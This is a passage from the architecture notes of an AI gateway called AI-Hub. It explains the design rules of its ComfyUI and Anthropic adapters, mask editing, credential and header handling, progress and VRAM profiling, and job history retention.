# Architecture notes

The detailed design reference of AI-Hub: per module, what it does, the rules it keeps
and WHY — most rules here exist because breaking them fails silently, and many name
the measurement that found them. `CLAUDE.md` is the short map; this file is where to
look (grep the symbol) before changing a mechanism. Moved out of `CLAUDE.md` on
2026-10-02 unchanged apart from headings. Keep it current when a mechanism changes.

## Contents

- [Modules](#modules): [main.py](#mainpy), [adapters.py](#adapterspy), [RunPod Serverless](#runpod-serverless-runpodadapter), [RunPod volume sync](#runpod-volume-sync-rpvolume--s3vol), [meshy.py](#meshypy), [cloudtask.py](#cloudtaskpy), [tripo.py](#tripopy), [faults.py](#faultspy), [jobs.py](#jobspy), [store.py](#storepy), [admin.py](#adminpy), [Media statistics](#media-statistics--the-job-store-not-the-call-log), [stats.py](#statspy), [responses_bridge.py](#responses_bridgepy), [anthropic_bridge.py](#anthropic_bridgepy), [openai_image_bridge.py](#openai_image_bridgepy), [reasoning.py](#reasoningpy), [previewanim.py](#previewanimpy), [netscan.py](#netscanpy), [power.py](#powerpy--backend-power-control), [Managed hosts](#managed-hosts), [thunder.py](#thunderpy), [hostapi.py](#hostapipy), [services.py](#servicespy), [sshrun.py](#sshrunpy), [hostctl.py](#hostctlpy), [modelsync.py](#modelsyncpy), [loratags.py](#loratagspy), [Model sources](#model-sources), [ops/](#ops)
- [Request flow](#request-flow)
- [Routing rules](#routing-rules-resolve_routesget_gen_routes--alias_entry)
- [Auth / multi-user](#auth--multi-user)
- [Stats recording](#stats-recording)
- [Voice cloning](#voice-cloning-v1audiospeech)
- [Tests — what each one guards](#tests--what-each-one-guards)

## Modules

### `main.py`

Config loading, health/discovery loop, routing, all HTTP
endpoints, auth/quotas, call parking, generation orchestration, the Responses
bridge. Module-level globals are the entire app state: config-bound
(`backends`, `virtual_models`), discovery-bound (`backend_models`,
`backend_pricing`, `backend_loras`, `backend_healthy`), live (`backend_inflight`,
`_gen_tasks`, `users`/`_users_by_key`), and `backend_adapters`. `load_config()`
rebinds config globals (its `backends:` section only via the one-time store import,
see `store.import_config_backends`), `refresh_backend()` populates discovery ones, and
`build_backend_adapters()` (re)binds one adapter per backend — keeping the INSTANCE
of a backend whose settings did not change and handing a changed one's runtime state
to its replacement (`adapter.adopt_state`: ComfyUI's restart cooldown, the running
jobs' prompt registry, and while the URL holds the slot-type cache and watchdog; a
cloud adapter's balance while url+key hold; a chat adapter's learned "rejects
`cache_control`" verdict while the URL holds). Rebuilding everything on every save reset
the auto-restart cooldown and orphaned the prompts of running jobs. A save that lands
while a discovery poll is in flight: `refresh_backend` hands what the poll wrote onto
the replaced instance to the current one (`adopt_discovery`, same URL/account rules)
and continues on the current one.

### Mask edits (`maskedit.py`, `adapters.mask_slots`)

One public mask contract for every client and model: a PNG, **white = change, black =
keep**. A slot is a mask only by an explicit role — ComfyUI mapping `role: "mask"` +
`mask_for` (`adapters._comfy_mask_target`), a cloud catalog slot named
`input_image_mask`/`mask_image` only when `maskedit.MASK_CONVENTIONS` has the model
(`adapters._cloud_mask_roles`). `adapters.mask_slots` reads the roles off
`public_fields`, so schema, playground and dispatch share one answer. WHY explicit:
a `LoadImageMask` loader defaults to the alpha channel, so an opaque black/white PNG
is an EMPTY mask — the job succeeds and changes nothing; and a cloud model's convention
is not in its slot name: measured 2026-12-18 with the mask on an untypical spot (a
cactus on the floor), Ideogram 4.6 advanced, nano-banana-3-advanced, pruna
p-image-2-advanced and moss-anypaint read white = change, gpt-image-2 (and its -2-5/-2-6
flare/sunburst variants; the -custom ones are unverified) needs alpha
(transparent = change) and returned a black frame for an opaque mask. A model with a
mask slot but no table entry is offered as a plain image slot, never guessed. Local
inpaint workflows read the mask via `LoadImage` + `ImageToMask(red)` and edit a
crop around it (`Bounded Image Crop with Mask` → `SetLatentNoiseMask` → `Bounded
Image Blend with Mask`): the plain latent mask let Ideogram draw objects bigger than
the mask and cut them at its edge. Dispatch: `main._prepare_masks` converts per
(kind, model) of each candidate (`_mask_key`) in a worker thread inside
`run_generation` BEFORE `jobs.create` (scaled to the source AS SHOWN: `maskedit.image_size` swaps w/h
for EXIF orientation 5–8 — a portrait phone photo is stored landscape) — a mask without its source image or an
unreadable one is a 400, never a job that edits nothing (or a billed task); `build_req`
picks the candidate's variant, so a failover re-derives it. `tests/test_mask_edit.py`.

Playground (`admin._playground_form`): every image slot is a CARD (`.pg-card`, its
name as heading, the picture that will be sent as preview, Upload / job picker /
"✕ Remove" — Remove enables a hidden `clear__<slot>`; `_PG_CARD_JS` shows a picked
file at once). A mask slot has no card: its brush (`_PG_MASK_JS`, a canvas at the
source's natural size) lives on its SOURCE's card (`_pg_mask_pairs` maps
`mask_slots` to playground keys), and on submit goes out as a black/white PNG data
URL in `maskdata__<slot>` — untouched → nothing posted (the kept mask stays), painted
empty → `clear__<slot>`. The card is `data-live-skip`: the 2 s live tick would
otherwise replace a half-painted canvas. `generate()` refuses a `maskdata` that is
not a readable PNG (400, no job) and stashes source and mask also under `@source` /
`@mask` — role keys that never go out as images (`_pg_slot_sources` skips `@` keys).
On a model switch `_pg_slot_sources(stash, slots, pairs)` puts `@source`/`@mask` into
the new model's source and mask slots FIRST, whatever they are named, and never lets
the mask's bytes fill any other slot (name or order rule) — a mask in a reference slot
is sent as a black/white picture and the job "succeeds". `edit=1` narrows the model
list to `_pg_edit_rows` (non-empty `mask_slots`); beside Generate the selected
model's price, or "price unknown" for a cloud model without one. "↻ Continue editing"
(`pg_continue`, POST, under image results only) puts the result into `@source` and the
job alias' source slot, and sets `@mask` + the mask slot to the mask THIS result was
made with — read from the job's stored inputs (`jobs.input_path`), never the kept one
(a job opened from the list would get another picture's mask); a job without a mask
input leaves none (Kai 2026-12-19: continuing means the same spot again; the server
sizes a mask to its source). A pruned artifact is a 404 with the stash untouched.
`tests/test_playground_mask.py`.

### `adapters.py`

The pluggable per-backend protocol seam. `BackendAdapter`
ABC; `OpenAIAdapter` (`dispatch()` forwards chat/completions/embeddings,
owns the in-flight counter incl. the streamed-`finally` decrement; streamed
chat SSE is rewritten to strict OpenAI shape by `_StreamNormalizer` — no
null-valued delta keys, the terminal usage chunk only for clients that sent
`stream_options.include_usage`; strict clients like Hermes abort on the raw
LocalAI shape; a backend's `stream_reasoning_as_content` model-globs relabel
stream `reasoning` deltas as `content` — LocalAI marks EVERY delta as
reasoning when the rendered prompt contains a thinking marker, e.g. Gemma-4's
pre-closed `<|channel>thought` tail, although the model can only emit plain
answer text then) and
`ComfyUIAdapter` (`type: comfyui`; `discover()` via `/object_info` →
models + **installed LoRAs** (the MB-sized body parsed in a worker thread,
`_parse_object_info` — never on the loop; and since a thread does NOT free the loop
from `json.loads`, which holds the GIL for the whole call — ~16 ms stall per poll,
measured 2026-11-18 — an UNCHANGED body is not parsed at all: its sha256, which does
release the GIL, is compared with the last poll's, `_oi_cache`; the returned sets are
copies; `test_comfy_discover.py`), plus an
**executor watchdog** via `/queue`:
same head prompt pending with an idle executor across ≥2 checks and
≥`stuck_after_s` (default 90) → `ComfyExecutorStuck` → the normal DOWN path
in `refresh_backend` (ComfyUI answers HTTP even when its prompt worker died —
measured 2026-07-30, CUDA fault); `restart()` = ComfyUI-Manager
`/manager/reboot` (transport error on the POST is the expected success
signal, 404 = Manager missing, then ≤120 s wait for `/object_info` to
return); `refresh_backend` triggers opt-in `auto_restart` per backend
(`restart_cooldown_s`, default 600, one attempt per cooldown,
`_comfy_restarting` guard; deliberately not gated on inflight — stuck means
nothing executes). `exec_stuck`/`last_restart*` surface in `/health` + the
Backends tab (⟳ restart action). `generate()` submits a parametrised
workflow, polls `/history` every `poll_interval` (default 1) until the backend's
`max_wait` (default 600) — the gateway's cap on ONE generation; ComfyUI itself has
none — then stops its prompt and raises `TimeoutError`, and fetches `/view`. Every
stop goes through `_stop_prompt`, which is TARGETED: a bare `/interrupt` stops
whatever executes, and a cancel or `max_wait` of a prompt still WAITING killed a
stranger's run (which then failed over, or was charged an execution fault). It asks
`/queue` first — ours running → `/interrupt {"prompt_id"}` (current ComfyUI checks the
id, an older one ignores it, and ours is the running one), pending → `/queue
{"delete":[id]}`, gone or `/queue` unreadable → nothing. `generate()` registers
`_prompts[job_id]` while it polls and stops its own prompt when the worker task is
CANCELLED; a history entry carrying `execution_interrupted` (someone stopped it on the
box) raises `ComfyPromptInterrupted`, which `_run_job` ends the job on — no failover,
no execution fault. `test_gen_cancel.py`. Both
fields are edited in the Backends tab: backends come from the store only (a
config.yaml `backends:` section is imported once, `_import_config_backends`), so
config.yaml cannot supply them. `TimeoutError` sits in `_GEN_FAILOVER_ERRORS` so it fails over,
but `_fault_label`/`_gen_exhausted_msg` keep it NAMED apart from a real connection
fault and from an httpx transport timeout — reporting a `max_wait` expiry as
"unreachable (connection)" sends you diagnosing the network instead of the
workflow, and the cap is spent PER CANDIDATE.) `AdapterContext` injects app services.

The `Wan-LowRAM` example and stored alias bound image size before sampling:
`ImageScaleToTotalPixels` node 173 feeds both `WanImageToVideo.start_image`
and `GetImageSize`, targeting 0.4 MP on a 32-pixel grid. Capping only the
dimensions would leave image conditioning inconsistent with the latent canvas.
Previously an unscaled 1024-square upload with 81 frames took about ten minutes
before being interrupted on the RTX 3090; no missing weights or Wan OOM was
observed. The existing Q5_K_M experts and 4-step I2V Lightning LoRAs stay in
place. A real Hub job with the updated workflow delivered an 81-frame
640-square H.264 MP4 in 168.566 s, including download and decoded-frame checks.
This is alias configuration using an existing core node, not a new adapter
mechanism. Inputs, precision choices and verification limits are recorded in
`sample_comfyui_workflows/README.md`, section `Wan-LowRAM`.

`FastH3-I2V` is likewise configuration, not a new adapter: one gitignored
native H3 workflow, per-backend model/VAE pins, and the existing job delivery
path including generated audio. Trim uses NVFP4 on GB10 and INT8 ConvRot on
Ampere; its 8-step VSA schedule keeps 20% of video tiles and exact conditioning
rows. The INT8 model must not use Comfy Kitchen dense attention. The light
video VAE is pinned only on ComfyUI 0.42 (RTX 3090); the 0.37 DX installation
does not infer its decoder depth, so it keeps the full INT8 video VAE.
H3 itself aligns frames to `17k+5`; the alias deliberately does not set
Wan's `4k+1` raster. Identical real Hub I2V jobs with downloaded, decoded
video and non-silent stereo audio verified both backends. Precision choices,
job IDs, timings and Trim's experimental I2V quality limits are recorded in
`sample_comfyui_workflows/README.md`, section `FastH3-I2V`.

`AnthropicAdapter` (`type: anthropic`, subclasses `OpenAIAdapter`) serves
**`/v1/messages` only** — a licence boundary enforced in routing
(`main.serves_path`), not just documented: a Claude subscription token covers
Claude Code, not re-serving Claude as an API. It is a VERBATIM passthrough, so
three things that run for every other backend must not run there —
`_StreamNormalizer`, `apply_reasoning()` and `sampling_defaults` — else
`cache_control` breakpoints (full-price context re-reads without them), thinking
signatures and fine-grained tool streaming are lost. The three seams that make
this a subclass instead of a fork: `_payload()` (verbatim vs. sampling+reasoning),
`_backend_auth()` (`x-api-key` vs. OAuth bearer + `oauth-2025-04-20` beta appended
to the CLIENT's beta list) and `_usage_of()` (`input_tokens`/`output_tokens`
incl. cache reads, else every subscription call books 0 tokens). The same
`OpenAIAdapter` also serves `/v1/messages` for chat backends by calling
`anthropic_bridge` in both directions, which is what lets ONE alias hold an
Anthropic backend AND an OpenRouter model with normal failover between them.
**Prompt-cache breakpoints on the bridge are automatic** (`keeps_cache_control`;
the per-backend `prompt_cache` checkbox is gone and a stored value is ignored):
kept for a public URL (OpenRouter forwards them to Anthropic/Gemini models — dropped,
the whole context is billed at full price every turn, silently), dropped for a LAN
URL (`is_lan_url`: no token billing) and dropped for a backend LEARNED to reject
them. Learning: when the translated body really carries a breakpoint,
`_dispatch_messages` hands the dispatch a lazy `NormalizedRequest.cache_fallback`
(the same messages without them); `_dispatch_once` / `_dispatch_stream` answer an
upstream **400** — known at stream OPEN, before any byte reaches the client — with
ONE retry on the same backend, same in-flight slot, same `_Call`: the body is
re-derived through `_payload` (sampling/reasoning as on the first attempt) and
`_encode`d once, and the call log gets ONE row with the retry's status and the body
sent last (the elapsed time covers both attempts). Only a retry answering < 400
sets `_rejects_cache_control` (one WARNING per adapter): a second 400 had another
cause, and a 429/5xx proves nothing — learning from it would switch caching off
until restart. Any other status, or a body without breakpoints, is never retried;
the 400 never triggers failover. The verdict is memory-only (a restart re-learns it
with one extra 400) and survives a settings save via `adopt_state` (URL unchanged;
composite accounts pass it on to their `_text` adapter — for the same account only,
except Venice, whose verdict follows the URL alone: `VERDICT_NEEDS_ACCOUNT`). An `anthropic` backend
never enters this path. `test_prompt_cache_auto.py`.
`_client_credential` separates gateway auth from a Claude Code seat login:
`x-ai-hub-key: Bearer <gateway key>` wins over Authorization/x-api-key, including
an empty/invalid separate header (never fall back to a different identity).
Messages, count_tokens, model listing and model lookup share this resolution.
After the Messages gate authenticates a real user/master key, it marks
`request.state.gw_oauth_passthrough` only when the separate header was used;
bootstrap-open access cannot authorize provider OAuth. Normal allow-lists, quotas
and attribution still belong to the gateway user.
`AnthropicAdapter` with explicit `auth_mode: passthrough` consumes that mark and
accepts only the request's `Bearer sk-ant-oat…` credential. It restores that
credential solely to this dispatch's headers, never adapter/shared state, and
never falls back to a configured key. Configured `models` are required and form
the entire discovery result: no provider request without a client token, so an
expired token cannot turn a shared backend DOWN. Upstream auth failures return
to that client without failover. Claude Code owns token refresh. Existing
`subscription`/`api_key` modes continue using only stored credentials; the
Messages-only licence boundary is unchanged. Security boundaries, token isolation
and configured discovery are guarded by `test_anthropic_passthrough.py` and
`test_gateway_credentials.py`.
The config-backend editor receives `auth_mode` and `configured_models` separately
from the summary's numeric `models` count. Without these fields an Edit/Save
silently replaced client OAuth with stored-token auth and the exact ids with a
count; the rendered-form regression in `test_gateway_credentials.py` pins this.
`_HOP_BY_HOP` drops `x-ai-hub-key` alongside `x-api-key` and `authorization`;
outside the explicit Anthropic client-OAuth path no caller credential may reach
any backend. `_forward_headers` applies it (the one site that copies
client headers) and also drops RFC 7230 hop-by-hop headers (plus whatever
`connection` names), `expect`, `accept-encoding` (httpx negotiates what it can
decode — a browser's `br` came back as a body the gateway could not read), and what
identifies the client to a third party: `cookie`, `forwarded`/`x-forwarded-*`/
`x-real-ip`/`via`, `origin`/`referer`/`sec-*`, `x-source`. It stays a DENYLIST on
purpose: the Anthropic passthrough relies on whatever Claude Code sends
(`anthropic-*`, `x-stainless-*`, `x-app`, user-agent) and OpenRouter reads
`HTTP-Referer`/`X-Title` — an allowlist would silently strip the next such header.
The outgoing body is serialized ONCE (`OpenAIAdapter._encode`, compact UTF-8 like
httpx's own encoder): sent as `content=` bytes, not `json=` (which serialized it a
second time), and the same text is the stats row's request body — a multi-MB Claude
Code context cost ~25-30 ms/MB of event loop per pass. `stats._preview` likewise
collapses only the two ends it shows, never the whole body.
Going the other way, every response builder keeps only its OWN headers
(`call.rheaders` = `x-gateway-backend` + `x-reasoning-control`; a builder that
re-wraps a dispatch response — both bridges, `main.responses` streamed and plain —
copies them with `_gateway_headers`) — an upstream
`content-length` would describe a body the gateway re-serializes — with ONE
exception: `_ratelimit_headers()` carries the upstream's `retry-after` through,
because that header is not diagnostics but an instruction to the caller. It is
merged in at every place that rebuilds a response from an upstream one
(`_dispatch_once`, both stream error paths, `_anthropic_error`, and the two
HTTPException re-raises in `main.responses` — plain and streamed), covered by
`test_ratelimit_headers.py`. Dropping it fails silently — the client still gets
its 429 and just retries blind: measured 2026-09-01 on prod, one Claude Code
request became ~10 upstream calls in 20 s against `api.anthropic.com`, which had
said exactly how long to wait.
Workflow injection is **mapping-driven, convention-free** (`_apply_mapping`
sets `workflow[node].inputs[field]` — never to a list, which ComfyUI reads as a LINK,
and to an object only where the workflow holds one; `main._client_param_refusal` 400s
such values up front, and a client string for a mapped FILE field (`is_file_param`: a
name ending in `path` or a `_FILE_FIELDS` field — NOT "mesh" anywhere, which caught
`mesh_format`/`remesh_mode` enums) whose VALUE names a file (`looks_like_path`: a
separator, `~`, or an extension — a bare `x.glb` resolves in the shared input dir), i.e.
a path on the backend box, another job's output included, unless `_params_trusted`
(an admin key via `gate_request`'s `gw_admin`, or bootstrap-open — the console's
playground qualifies through its self-call's admin key, not by a /ui rule) or the
entry carries `client_path: true` (Mapping editor checkbox *client may send a backend
path* on every file row; unticked = cleared);
judged over the requested alias's mapping — `test_mapping_values.py`); a file field
whose entry carries `required: true` (checkbox *required* on the same row, same
unticked = cleared rule — the editor rebuilds the mapping from the form, so a flag
without a checkbox would vanish on the next Save) is refused by
`_missing_required_file` with 400 when the request sends neither `files.<name>` nor a
non-empty path under `params`, right after `_client_param_refusal` and before the job
row; the schema shows it as `files[].required` (`test_required_file_param.py` — without
it the workflow ran on its baked-in value: a late failure on an empty path, or a result
built on a file the client never sent); a mapping
`label` is the param's public
API name — incoming values are accepted under label OR param, and the
auto-random seed keys on that effective name (`''` counts as unset);
Send to Playground (`admin.job_to_playground`) also carries the values the gateway DREW
— `meta.seed` and the 🎲 `meta.random` (node.field) mapped back to their params by
`_job_drawn_values` — because `inputs.params` holds only what the client sent: without
them the rerun drew a new seed and the picked result could not be reproduced
(`test_playground_files.SendToPlaygroundSeed`). Its reference images REPLACE the kept
images in the per-user stash (`_pg_images`; kept meshes/audio stay — a job does not
store uploaded files): adding them next to an older upload let that upload still match
the next alias by slot name, so a Multiview job (`input_image_front`) rerun on
Trellis-Low (`input_image`) went out with the OLD picture (prod 2026-11-14). Which kept
image fills which slot is ONE rule, `admin._pg_slot_sources`, shared by the form and
`generate()`: same-named entries; only when no slot of the alias matches by name, the
kept images in stash order. `generate()` turns such a carried entry into the slot's own
(or drops it on "clear"), and "✓ kept" shows a thumbnail of exactly that entry
(`/ui/playground/kept/<key>?v=<hash>`) — before, nothing on the page said which picture
was kept (`test_playground_files.SendToPlaygroundImages`). A model SWITCH (`pgSwitch`
sends `from=<old model>`, read off the model select's `data-from`) keeps a field only
when the user changed it away from the OLD model's default, and never a model-bound one
(`admin._PG_MODEL_BOUND`: steps, cfg/guidance, sampler/scheduler, LoRA + strength,
use_magic_prompt, megapixels, `value_*`, `*_tokens`; `admin._pg_switch_vals`): the fields
are prefilled with the old alias's defaults, so an untouched Turbo "steps 8" became the
next model's steps, a Flux LoRA went into a Qwen workflow and Qwen's
use_magic_prompt=false switched Ideogram's magic prompt off (`test_pg_switch_carry`).
Without `from` (Send to Playground, the post-Generate redirect) every value lands.
The playground renders such a drawn
param (`admin._drawn_param`) BLANK — `_alias_defaults` skips it — because it sends
every filled field: prefilled with the workflow's value, every playground run used
that one seed while the API drew a fresh one (`DrawnFieldsStayBlank`);
the playground's "(from a job…)" pickers (`admin._pg_history_opts`, the last
`_PG_HISTORY_JOBS` media jobs) keep a hidden `<select name="hist__<param>">` as the
form value and `_PG_HIST_JS` turns it into a search box — matching option text AND
value, so a pasted full job id finds its artifacts (the label carries the 8-char
id) — plus a thumbnail of a picked image from the option's `data-src` (result →
`/ui/playground/result/<id>/<n>`, stored input → `/ui/job/<id>/input/<n>`; mesh
results carry none); the wrapper is `data-live-skip` like the model picker, since a
morph would strip the enhancement (`RecentArtifacts.test_picker_options_carry_job_id_and_thumbnail`);
`_apply_lora_cascade` drops client LoRAs into free stack slots (so with a pinned
`lora_01` the client's `lora_01` runs in `lora_02`; the job view tags each client
`lora_N`/`strength_N` row with its landing slot from `meta.loras` via
`admin._lora_landing` — the raw key beside the pin read as "slot 1 used twice",
`test_job_lora_slots.py`); `_apply_fixed`
applies admin pins (the API can't override a pinned `(node,field)`);
`_apply_bypass` runs LAST (per-backend `bypass` node ids): ComfyUI mode-4 —
remove each node and reconnect its consumers to the same-typed input (k-th
same-typed output → k-th same-typed link input, via cached `/object_info`
slot types; single-link fallback when types are unknown);
an image slot mapped `on_empty: disable` and left empty prunes a whole DEAD
BRANCH (`_prune_branch`, not just the loader): the cascade follows consumers that
lose a **required** input — ComfyUI aborts the prompt on one, so they cannot run
either — and stops at an **optional** socket, which is the point of the mode
(measured 2026-08-30 on trellis2-multiview: the back loader's
`Trellis2PreProcessImage.image` is required and must go, the generator's
`back_image` is optional and stays). `required` per class comes from the same
`/object_info` cache the bypass rewiring uses (`_node_type_entry`'s `req`), loaded
only when such a slot is actually empty; an unknown class stops the cascade
(pre-cascade behaviour — never guess what a node needs). A branch that would take
the alias's `output_node` with it fails the job UP FRONT naming the slot, instead
of submitting a workflow that cannot deliver. The same slot's `on_empty_bypass`
(`slot_empty_bypass`, Mapping's *also bypass* field) names main-path nodes that
only exist for that image; those are BYPASSED, not pruned (pruning cuts the path
behind them), by joining `req.bypass` for the single `_apply_bypass` pass, so both
sources dedupe, chain-resolve and report together under `bypassed`. The cascade
never enters a listed node, EVEN over a required socket (`_prune_branch(keep=)`):
otherwise it pruned the node before the bypass ran and followed on to the output —
measured 2026-09-24, Qwen2.1: ColorMatchV2's required `image_ref` took the only
PreviewImage along, "Prompt has no outputs" on every text-only request;
**Live progress** (`_ws_progress` + the pure `_progress_apply`/`_progress_view`):
REST cannot say how far along a run is — `/queue` names the running prompt and
`/history` appears only once it is over — so the job view had to estimate from the
median of past runs. The sampler's own step counter (the `25/35` ComfyUI prints) is
published on the **websocket** only: `progress` `{value,max,node,prompt_id}` and
`progress_state` `{nodes:{id:{value,max,state}}}`. `generate()` submits with a
`client_id` and a task connects to `/ws?clientId=` with the SAME id — 0.30 broadcasts
progress to every listener, 0.34 measurably does not (2026-09-03), and the id is what
works on both. Every message carries a `prompt_id` and one that is not ours is
DROPPED: under 0.30's broadcast a job would otherwise display a stranger's steps,
which is worse than showing none. It runs BESIDE the `/history` poll, never instead
of it (the poll still owns outcome, timeout, disconnect grace and failover), is
cancelled in a `finally`, and reports `None` at the end so a finished row cannot keep
a stale "25/35". Any failure — no `websockets` (it ships with `uvicorn[standard]`,
like watchfiles), a refused socket, an unknown shape — silently leaves the median
estimate in place. The ETA is derived from the seconds per step measured in THIS run,
timed from the FIRST step and restarted whenever the node changes or the counter goes
backwards: timing from submit charges the model load to step one and predicted 250 s
for a job that took 15 (measured 2026-09-04). Fed to `main.gen_progress` via
`ctx.note_progress(job_id, …)` (in memory — it updates several times a second and a
restart forgets it, which is correct); `_job_view` prefers it (`progress_basis:
"live"`) over the median, and the console shows `running 25/35`, `~8.9 min left` and
a bar on the job page. Covered by `test_ws_progress.py`.
**Whole-workflow progress from recorded node timings** (`nodeprofile.py`, pure; folded
in by `_progress_apply`): the step counter covers the ONE node that samples, so a mesh
workflow read `35/35`, 100 %, while decode/remesh/texture still had minutes to go. The
feed therefore also folds `execution_start`, `execution_cached`, `executing` and
`execution_success|error|interrupted` (shapes verified against ComfyUI's execution.py
/ main.py, 2026-11-12) into per-node seconds; a successful run returns them from
`_execute` as `meta.node_times` (`{v, nodes:[{id,title,s,steps?}], cached, total_s,
wait_s}`, execution order). The next run fetches a PROFILE once
(`AdapterContext.gen_profile` → `main._gen_profile` → `jobs.node_time_records`, in a
worker thread): the median seconds per node over the last 10 done runs of the alias ON
THIS backend, else of its other backends flagged `foreign`. `nodeprofile.overall` reads
the live state against it: (expected seconds of finished nodes + the running node's
share) / expected total of the nodes that will execute. The rules, each pinned in
`test_node_profile.py`: nodes in `execution_cached` and nodes the submitted workflow
does not contain leave the plan (a warm rerun skips the loaders — counting them stalls
the bar); time is booked on `display_node` (an expanded node runs as internal children);
the running node's share comes from its step counter when it counts, else from elapsed
vs expected (capped at 95 %); a different step count scales that node; the ETA is the
remaining expected seconds × this run's pace (actual/expected of finished nodes, clamped
0.33–3) plus the sampler's own measured ETA for the running node; a `foreign` profile
gives shares only — no ETA until this run has measured its pace (another GPU's seconds
are not this one's); the overall fraction never goes backwards; and because a VAE decode
or mesh export sends nothing for minutes, the ws loop re-computes the view every
`_PROGRESS_TICK_S` (1 s) — a separate ticker task, not a `recv()` timeout (a box that
broadcasts anything more often than the tick would starve a timeout). Review fixes
(2026-11-12): a FINISHED node keeps this run's step scale (else a 40-step sampler over a
20-step profile reads as "twice as slow" and doubles the ETA); a node whose counter
restarts or changes its max counts several `phases` and is timed by elapsed, never by
its counter; a finished visit shorter than 1 s and 10 % of its expected time is a LAZY
node's first pass, not "done"; the socket connects BEFORE `/prompt` (ComfyUI drops
messages for a client not yet connected — the loader's `executing` was lost on an idle
box) and buffers until the prompt_id is known, then replays through the gate; a feed that
dies mid-run (`run.broken`) records nothing; and `quiet_s` (seconds since the last real
message) keeps `progress_age_s` honest despite the per-second re-emits. The view then says `basis: "profile"` and
`fraction`/`eta_s` are the WHOLE workflow's (the API's `progress`/`eta_s`/
`progress_basis: "profile"`); the node detail stays in `step`/`steps`/`node_eta_s`/
`node_title`. No profile (first run, no feed) → exactly the node-level feed of before.
The job page lists a finished run's `node_times` as "Time per node".
**GPU load and VRAM beside the node times** (`nodeprofile.note_hw`, display only —
`build`/`overall` never read it): while a prompt runs, two sources book device readings
on the node that is running. VRAM comes from `GET /system_stats` (`total − free` of the
first device), probed by `_poll` at most every `_HW_SAMPLE_S` (2 s) while the prompt is
not done; GPU LOAD is not in ComfyUI's REST at all and comes from the
`crystools.monitor` broadcast on the progress socket (`_note_monitor`), where that
plugin is installed. The record gains per node `gpu` (mean %) and `vram` (peak MiB) and
a run block `hw {gpu[], vram[], gpu_avg, vram_max, vram_total}` (curves of ≤ 60 points,
MiB); `VERSION` stays 1. Rules, pinned in `test_node_profile.py` (`HwSamples`),
`test_ws_progress.py` (`HwMonitor`, `HwPollSample`) and `test_node_times_table.py`:
a monitor's −1 (or a non-finite value) is "no reading", never a value (measured
2026-11-18: Crystools reports VRAM −1 on the unified-memory box while `/system_stats`
is right); the two VRAM sources count differently and the peak is a max, so Crystools'
VRAM goes to its own series (`vram2`) and `record` uses it only when the probe never
answered; nothing is booked before the run executes (`exec_at`) — a prompt queued
behind another one would record THAT job's load and peak as its own; a reading while
no node runs goes to the curve only; the raw curves halve their resolution past
`HW_RAW_MAX` (a run of hours stays bounded) and the run's mean load is therefore summed
separately, not read off the merged curve; the monitor message is consumed BEFORE the
pre-submit buffer and the prompt_id gate (it carries no prompt_id and arrives every
second), never sets `msg_at` and never raises (an exception in the ws loop marks the
feed `broken` and costs the timing record — `record` likewise drops the hw part rather
than the record on any trouble); the `/system_stats` probe runs
as its own single-flight task, so a hanging probe never delays a poll tick, its failure
never ends a job, and it never counts as "reachable" for `disconnect_grace`. The job
page shows only the columns that have data (no monitor → VRAM only; old rows → the
old table) and says the values are the whole device's, not the job's.
**Persistent run profile** (`jobs.run_profile` + `nodeprofile.parse_torch_vram` /
`vram_summary`): `jobs.prune_once` deletes finished `jobs` rows past their TTL, which
used to wipe both the whole-workflow progress profile (`jobs.node_time_records`) and
any measured VRAM footprint of an idle alias. `_mark_done` therefore also writes a
compacted copy (`_compact_record`: the 60-point `hw` curves stripped, scalars and node
times kept) into `run_profile (job_id, alias, backend, finished, record_json)` (index
`run_profile_ab`), trimmed per `(alias, backend)` to `PROFILE_KEEP` (10) newest runs and
never touched by `prune_once` or `_delete`; `jobs.init` backfills it once when empty
from existing `done` jobs, and console alias rename/delete move or drop its rows
(`rename_profile_alias` / `delete_profile_alias`). Alongside whole-device VRAM,
`sample_vram` records `vram_proc` = summed `torch_vram_total` from `/system_stats`
(`parse_torch_vram` → `hw.vram_proc_max` + node `vram_proc`): ComfyUI's own PyTorch
reservation without other processes on the box (excluding the CUDA context overhead),
falling back to whole-device VRAM marked `(device)` for older records. `ComfyUIAdapter`
probes `device_vram_total` best-effort via `/system_stats` at the end of `discover()`
(any error or non-200 is swallowed and keeps the previous value; same-URL
`adopt_discovery` carries it over), bound into `admin._backends_section` via
`main._backend_vram_total` so the alias editor shows `Ø VRAM` / `max` / `runs` next to
each backend's total VRAM (amber > 90 %, red > 100 %) and labels `+ Add backend…`
options with `— X GB VRAM` when known. Pinned in `test_run_profile.py`,
`test_node_profile.py` (`HwSamples`) and `test_comfy_discover.py`.
**Job history** (`jobs.job_history` + `job_history_thumb`): the TTL prune (prod 48 h)
took the prompt, seed, parameters, error and output hashes with the job row. Every
finished MEDIA job (not `chat`/`response`, never a live row) now leaves one compact
row, written by the terminal writers themselves over their own connection —
`_mark_done` (first terminal write only, `rowcount == 1`), `fail`, `reconcile_orphans`
— and refreshed by `merge_meta` (late cloud trace on a cancelled row) and `hand_over`
(owner follows). `_record_history` reads the `jobs` row, never writes it
(`finished` = `updated`), does no file I/O and no Pillow (some callers are sync on the
loop or in a CancelledError handler), and is wrapped so a history failure never breaks
the terminal write. `_history_summary` is pure: every meta key is kept (new keys come
along) except `node_times` → `run` (total/wait + scalar `hw`; per-node times stay in
run_profile); `inputs` is never capped as a whole (only a single string > 64 KB),
every other value > 8 KB JSON becomes `{_truncated, head}` (the summary's own keys
`run`/`outputs`/`result_count` win over a meta key of that name); `input_images` keep
n/slot/mime/bytes/sha256, `outputs` n/mime/kind/name/sha256/bytes (`complete` now
writes `bytes` into the result manifest). Failed jobs carry only inputs, error,
attempts and the cloud trace (no seed/hash — the build summary never reaches a failed
row). The thumbnail (≤ 256 px WebP of the first IMAGE result; none for video/audio, a
3D job's first image may be a texture) is made in `complete` OUTSIDE the transaction
and lives in its own table, so summary upserts never touch it. `init` backfills an
empty history from finished media rows WITHOUT thumbnails (init runs on the loop);
`prune_once` runs `_history_backstop` before each `_delete` (row if missing,
thumbnail from the result file if missing). `prune_once`/`_delete` never delete
history; `history_prune_once` (each prune tick) drops rows older than
`jobs.history_days` (default 365, 0 = forever; a blank Server-tab value "" falls back
to 365 in `init`). Readers `history_get`/`history_thumb` check NO owner (the caller
applies the visibility rule), `history_recent(owner=None)` is the admin view,
`history_recent(before_id=)` pages by a (finished, rowid) keyset (a restart stamps many
rows with one second), `history_delete` removes a row early and leaves a
`history_deleted` tombstone in a still-living job's meta, so merge_meta, hand_over, a
backfill or the prune backstop never bring it back. `history_days` is bounded
